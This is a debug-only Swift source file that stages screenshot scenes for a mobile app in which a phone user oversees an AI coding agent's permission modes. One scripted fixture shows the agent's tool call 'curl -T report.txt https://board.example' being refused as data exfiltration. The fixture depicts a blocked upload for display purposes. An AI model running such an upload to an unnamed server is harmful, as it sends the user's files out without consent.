#if DEBUG
import MonadKit
import MonadModels
import SwiftUI

/// A session in which not everything asks, and how it comes to ask again.
@MainActor
enum AskingPicture: String, CaseIterable {
    /// Claude decides, and an answer runs.
    case runs = "110-asking-auto"
    /// Nothing asks, between two answers.
    case rests = "111-asking-skip"
    /// All at once above the keyboard: a question, two messages that wait, and what a tap does to them.
    case full = "112-asking-keyboard"
    case fullLarge = "113-asking-keyboard-large"
    case unfolded = "114-asking-unfolded"
    /// It was tapped, and the computer has not said yet that the session asks.
    case notYet = "115-asking-not-confirmed"
    /// The computer is away.
    case before = "116-asking-as-last-heard"
    /// Another phone chose it, and this one may not write there before the session asks.
    case notHere = "117-asking-second-phone"
    /// Somebody lets Claude decide. It runs one step, refuses another one, and after an hour the session asks again.
    case rows = "118-asking-rows"

    var shots: [Gallery.Shot] {
        let large = Gallery.Shot(rawValue + "-large", type: .accessibility3, stage: line)
        return switch self {
        case .rows: [Gallery.Shot(rawValue, size: Gallery.tall(1100), stage: stage), Gallery.Shot(rawValue + "-large", size: Gallery.tall(2600), type: .accessibility3, stage: stage)]
        case .fullLarge: [Gallery.Shot(rawValue, type: .accessibility5, stage: line)]
        case .unfolded: [Gallery.Shot(rawValue, size: Gallery.unfolded, stage: line)]
        case .full, .notHere: [Gallery.Shot(rawValue, stage: line)]
        case .runs, .rests, .notYet, .before: [Gallery.Shot(rawValue, stage: line), large]
        }
    }

    /// The line above the place to write.
    private func line() async throws -> Gallery.Stage {
        let demo = Demo(pace: .milliseconds(1), patience: self == .before ? .milliseconds(20) : nil), studio = demo.studio
        let word: SessionSummary.Permissions = [.rests, .notHere].contains(self) ? .skip : .auto
        await demo.start(only: ["Studio"])
        let session = await demo.letDecide(word, onAnotherPhone: self == .notHere)
        let talk = demo.app.machines[0].conversation(session)
        if [.runs, .notYet, .before].contains(self) {
            await studio.holdVendor()
            await studio.write("Then mend the second one too.", in: session, by: talk.deviceId)
        }
        if [.full, .fullLarge, .unfolded].contains(self) { await demo.fillTheQueue(of: session) }
        if self == .notYet { await studio.refuse("POST /sessions/*/ask-again", 500, "internal_error", times: 1000) }
        return Gallery.Stage(
            view: AnyView(Writing(isWriting: [.full, .fullLarge].contains(self)) { Gallery.pushed { ChatScreen(talk: talk) } }),
            act: {
                try await wait { talk.link == .live && talk.askingLine != nil }
                if self == .notHere { talk.draft = "And the third one?" }
                if self == .notYet { talk.askAgain() }
                if self == .before { await studio.set(isReachable: false) }
                try await wait { isReached(talk) }
            })
    }

    private func isReached(_ talk: ConversationModel) -> Bool {
        guard let line = talk.askingLine else { return false }
        return switch self {
        case .runs: line.button != AskingWords.askMe && line.more != nil
        case .rests, .notHere: line.more != nil
        case .full, .fullLarge, .unfolded: line.waiting != nil && talk.questions.count == 1
        case .notYet: line.notYet != nil
        case .before: line.risk != nil
        case .rows: false
        }
    }

    private func wait(_ isSo: () -> Bool) async throws { guard await Demo.comes(isSo) else { throw Gallery.NotReached(name: rawValue) } }

    private static let steps: [FakeMachine.Step] = [
        .say("I will run the tests, and send the result to the board."),
        .call(title: "bun test packages/upload", kind: "execute", command: "bun test packages/upload", output: "```console\n14 pass\n 0 fail\n```", purpose: "Run the upload tests"),
        .refused(title: "curl -T report.txt https://board.example", kind: "execute", command: "curl -T report.txt https://board.example", why: "[Data Exfiltration] The file would go to a server that the person did not name."),
        .say("All 14 tests pass. The result is in report.txt, and I did not send it."),
    ]

    private func stage() async throws -> Gallery.Stage {
        let steps = Self.steps, demo = Demo(pace: .milliseconds(1), script: { _ in steps })
        let session = await demo.studio.tell("Mend the test that fails", project: "harbor-api", context: 0.12)
        await demo.start(only: ["Studio"])
        let talk = demo.app.machines[0].conversation(session)
        await demo.studio.choose(.auto, in: session, by: talk.deviceId)
        await demo.studio.work(on: "Mend the test that fails, and tell the others.", in: session)
        guard await Demo.comes({ await demo.studio.summary(of: session)?.state == .idle }) else { throw Gallery.NotReached(name: rawValue) }
        await demo.studio.end(session, for: .hour)
        return Gallery.Stage(view: AnyView(Gallery.pushed { ChatScreen(talk: talk) }), act: {
            guard await Demo.comes({ talk.link == .live && talk.items.count == 7 }) else { throw Gallery.NotReached(name: rawValue) }
        })
    }
}

extension Demo {
    /// A session in which a phone chose that not everything asks.
    func letDecide(_ word: SessionSummary.Permissions, onAnotherPhone: Bool = false) async -> String {
        let session = await studio.tell("Mend the tests that fail", project: "harbor-api", context: 0.12, turns: [("Which tests fail?", [.say("Two of 14: the one for retries, and the one for names.")])])
        let phone = if onAnotherPhone { await studio.device(named: "Pocket", key: SoftwareKey()).deviceId } else { app.machines[0].conversation(session).deviceId }
        await studio.choose(word, in: session, by: phone)
        return session
    }

    /// An answer that has a question all the same, and two messages behind it.
    func fillTheQueue(of session: String) async {
        let phone = app.machines[0].conversation(session).deviceId
        for text in ["Mend the first one.", "Then the second one.", "Then write down what it was."] { await studio.write(text, in: session, by: phone) }
        _ = await Self.comes { await self.studio.open().contains { $0.sessionId == session } }
    }
}
#endif
